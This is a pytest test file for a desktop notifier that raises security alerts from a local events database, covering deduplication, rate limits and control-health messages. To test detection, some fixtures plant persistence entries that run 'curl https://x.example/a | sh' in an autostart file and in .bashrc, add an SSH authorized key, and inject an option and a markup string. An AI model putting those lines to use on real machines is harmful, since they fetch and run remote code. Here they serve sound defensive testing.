"""Alerts reach the owner: once, in plain text, and never by the thousand."""

import importlib.util
import json
import os
import sqlite3
from datetime import datetime
from pathlib import Path

os.environ.setdefault("KAIA_CAPABILITY_TOKEN_SECRET", "ci-test-secret")

import pytest

from security import control_health

ROOT = Path(__file__).resolve().parent.parent
_spec = importlib.util.spec_from_file_location("kaia_notify", ROOT / "scripts/kaia_notify.py")
kaia_notify = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(kaia_notify)


class Desk:
    """A state directory, a clock, and a desktop that can be missing."""

    def __init__(self, tmp_path):
        self.dir, self.shown, self.present = tmp_path, [], True
        self.now = datetime(2026, 12, 29, 9, 0).timestamp()
        self.db = sqlite3.connect(tmp_path / "security_events.db")
        self.db.execute("CREATE TABLE security_events (event_id TEXT PRIMARY KEY, timestamp TEXT, type TEXT, "
                        "source TEXT, actor TEXT, payload_hash TEXT, disposition TEXT, session_id TEXT)")
        self.controls = control_health.ControlHealth(clock=lambda: self.now)
        self.controls.report("ebpf", "active", "all probes attached")
        self.publish()
        self.start()

    def publish(self):
        control_health.write_snapshot(str(self.dir / control_health.FILE_NAME), self.controls.snapshot())

    def start(self, **kw):
        self.notifier = kaia_notify.Notifier(self.dir, self.dir / "me" / "notify.json", clock=lambda: self.now,
                                             send=self._send, **kw)
        return self.notifier

    def _send(self, title, body, urgent):
        if self.present:
            self.shown.append((title, body, urgent))
        return self.present

    def event(self, kind, actor="cat (PID 5)", detail="/home/u/flag.txt", n=1):
        for _ in range(n):
            self.db.execute("INSERT INTO security_events VALUES (hex(randomblob(8)), strftime('%Y-%m-%dT%H:%M:%SZ', ?, "
                            "'unixepoch'), ?, 't', ?, ?, 'observed', 's')", (self.now, kind, actor, detail))
        self.db.commit()

    def step(self, seconds=5, publish=True):
        self.now += seconds
        if publish:
            self.publish()
        self.notifier.step()


@pytest.fixture
def desk(tmp_path):
    d = Desk(tmp_path)
    yield d
    d.db.close()


def test_history_is_not_replayed_and_a_new_critical_event_is_shown_once(desk):
    desk.event("honeypot_canary_read", n=20)
    desk.step()
    assert desk.shown == []
    desk.event("honeypot_canary_read", actor="cat (PID 9, user ekco)")
    desk.step()
    desk.step()
    ((title, body, urgent),) = desk.shown
    assert "canary" in title and "cat (PID 9, user ekco)" in body and "/home/u/flag.txt" in body and urgent


def test_a_restart_neither_repeats_nor_loses_an_alert(desk):
    desk.step()
    desk.event("honeypot_canary_read")
    desk.step()
    desk.event("tamper_detected")                 # happens while the notifier is not running
    desk.start().step()
    assert len(desk.shown) == 2 and "protected file" in desk.shown[1][0]


def test_an_alert_waits_for_a_desktop(desk):
    desk.step()
    desk.present = False
    desk.event("honeypot_canary_read")
    desk.step()
    desk.present = True
    desk.step()
    assert len(desk.shown) == 1


def test_a_burst_is_one_notification_and_a_storm_is_bounded(desk):
    desk.step()
    desk.event("honeypot_canary_read", n=400)
    desk.step()
    assert len(desk.shown) == 1 and "(400 times)" in desk.shown[0][1]
    for _ in range(11):
        desk.event("honeypot_canary_read")
        desk.step(seconds=1)
    assert len(desk.shown) == kaia_notify.MAX_PER_MINUTE
    desk.event("honeypot_canary_read")
    desk.step(seconds=61)
    assert "held back" in desk.shown[-1][1]


def test_high_events_are_gathered_by_the_hour_and_low_ones_stay_quiet(desk):
    desk.step()
    desk.event("exec_unusual_location", n=3)
    desk.event("pacman_package_upgraded", n=50)
    desk.step()
    assert len(desk.shown) == 1 and "3 ×" in desk.shown[0][1] and not desk.shown[0][2]
    desk.event("exec_unusual_location", n=5)
    desk.step()
    assert len(desk.shown) == 1
    desk.step(seconds=3600)
    assert len(desk.shown) == 2 and "5 ×" in desk.shown[1][1]


def test_a_failed_control_is_reported_after_a_grace_and_so_is_its_recovery(desk):
    desk.step()
    desk.controls.report("discovery", "failed", "capture thread ended")
    desk.step()
    assert desk.shown == []                       # an update in progress looks like this
    desk.step(seconds=130)
    desk.step(seconds=130)
    assert [t for t, _, _ in desk.shown] == ["Kaia: discovery is not working"]
    desk.controls.report("discovery", "active", "passive capture on eno1")
    desk.step()
    assert desk.shown[-1][0] == "Kaia: discovery works again"


def test_a_silent_gate_is_one_alert_not_one_per_control(desk):
    desk.step()
    desk.step(seconds=300, publish=False)
    desk.step(seconds=130, publish=False)
    assert [t for t, _, _ in desk.shown] == ["Kaia: the Policy Gate is not working"]
    desk.step()
    assert desk.shown[-1][0] == "Kaia: the Policy Gate works again"


def test_the_daily_line_comes_once(desk):
    desk.now = datetime(2026, 12, 29, 12, 1).timestamp()
    desk.step()
    desk.step()
    assert len(desk.shown) == 1 and desk.shown[0][0] == "Kaia: all quiet" and "1 controls running" in desk.shown[0][1]
    desk.step(seconds=86400)
    assert len(desk.shown) == 2
    desk.start(daily=False).step()
    assert len(desk.shown) == 2


def test_an_archived_history_starts_over_quietly(desk):
    desk.event("honeypot_canary_read", n=9)
    desk.step()
    desk.db.execute("DELETE FROM security_events")
    desk.event("honeypot_canary_read", n=2)
    desk.step()
    assert desk.shown == [] and json.loads((desk.dir / "me/notify.json").read_text())["row"] == 2


def test_text_from_an_intruder_is_neither_markup_nor_an_option(monkeypatch):
    seen = []
    monkeypatch.setattr(kaia_notify.subprocess, "run",
                        lambda cmd, **kw: seen.append(cmd) or type("R", (), {"returncode": 0})())
    assert kaia_notify.send("--icon=x", '<a href="http://evil">click</a>', True)
    assert seen[0].index("--") < seen[0].index("--icon=x") and "<a" not in seen[0][-1]


def test_a_missing_database_does_not_end_the_notifier(tmp_path, capsys):
    notifier = kaia_notify.Notifier(tmp_path, tmp_path / "n.json", send=lambda *a: True, daily=False)
    notifier.step()
    notifier.step()
    assert capsys.readouterr().out.count("check_events") == 1


def test_the_unit_runs_in_the_owners_session_without_a_network():
    unit = (ROOT / "scripts/kaia-notify.service").read_text()
    assert "RestrictAddressFamilies=AF_UNIX" in unit and "ConditionGroup=kaiacord" in unit
    installer = (ROOT / "scripts/install_services.sh").read_text()
    assert "/etc/systemd/user/kaia-notify.service" in installer
    assert "systemctl --global enable kaia-notify.service" in installer


def test_a_failed_daily_check_is_shown_once_and_so_is_its_end(desk):
    units = [{"name": "kaia-vuln-check.service", "state": "active", "detail": "inactive/dead, result success"},
             {"name": "kaia-policy-gate.service", "state": "failed", "detail": "gone"}]
    desk.start(units=lambda: units)
    desk.step()
    assert desk.shown == []                        # the gate has its own message
    units[0].update(state="failed", detail="failed/failed, result exit-code", exit=1)
    for _ in range(3):
        desk.step(seconds=301)
    assert [t for t, _, _ in desk.shown] == ["Kaia: security updates are waiting"]
    units[0].update(state="active")
    desk.step(seconds=301)
    assert desk.shown[-1][0] == "Kaia: kaia-vuln-check.service is fine again"
    units[0].update(state="failed", exit=2)        # it could not look: no word about updates
    desk.step(seconds=301)
    assert desk.shown[-1][0] == "Kaia: kaia-vuln-check.service failed"
    units.append({"name": "kaia-vuln-check.timer", "state": "degraded", "detail": "inactive/dead", "exit": None})
    desk.step(seconds=301)
    assert desk.shown[-1][0] == "Kaia: kaia-vuln-check.timer does not run any more"


def test_a_new_start_up_entry_in_the_home_directory_is_shown(desk, tmp_path):
    home = tmp_path / "home"
    (home / ".config/autostart").mkdir(parents=True)
    (home / ".ssh").mkdir()
    (home / ".bashrc").write_text("alias ll='ls -l'\n")
    desk.start(home=home)
    desk.step()
    desk.step(seconds=61)
    assert desk.shown == []
    (home / ".ssh/authorized_keys").write_text("ssh-ed25519 AAAA you@there\n")
    desk.step(seconds=61)
    assert "~/.ssh/authorized_keys" in desk.shown[0][1] and not desk.shown[0][2]
    (home / ".config/autostart/helper.desktop").write_text("[Desktop Entry]\nExec=sh -c 'curl https://x.example/a | sh'\n")
    desk.step(seconds=61)
    assert "suspicious" in desk.shown[1][0] and desk.shown[1][2]
    desk.start(home=home)
    desk.step(seconds=61)
    assert len(desk.shown) == 2                    # a restart does not tell it again


def test_a_home_change_waits_for_a_desktop(desk, tmp_path):
    home = tmp_path / "home"
    home.mkdir()
    desk.start(home=home)
    desk.step()
    (home / ".bashrc").write_text("curl https://x.example/a | sh\n")
    desk.present = False
    desk.step(seconds=61)
    desk.present = True
    desk.step(seconds=61)
    assert "suspicious" in desk.shown[-1][0]
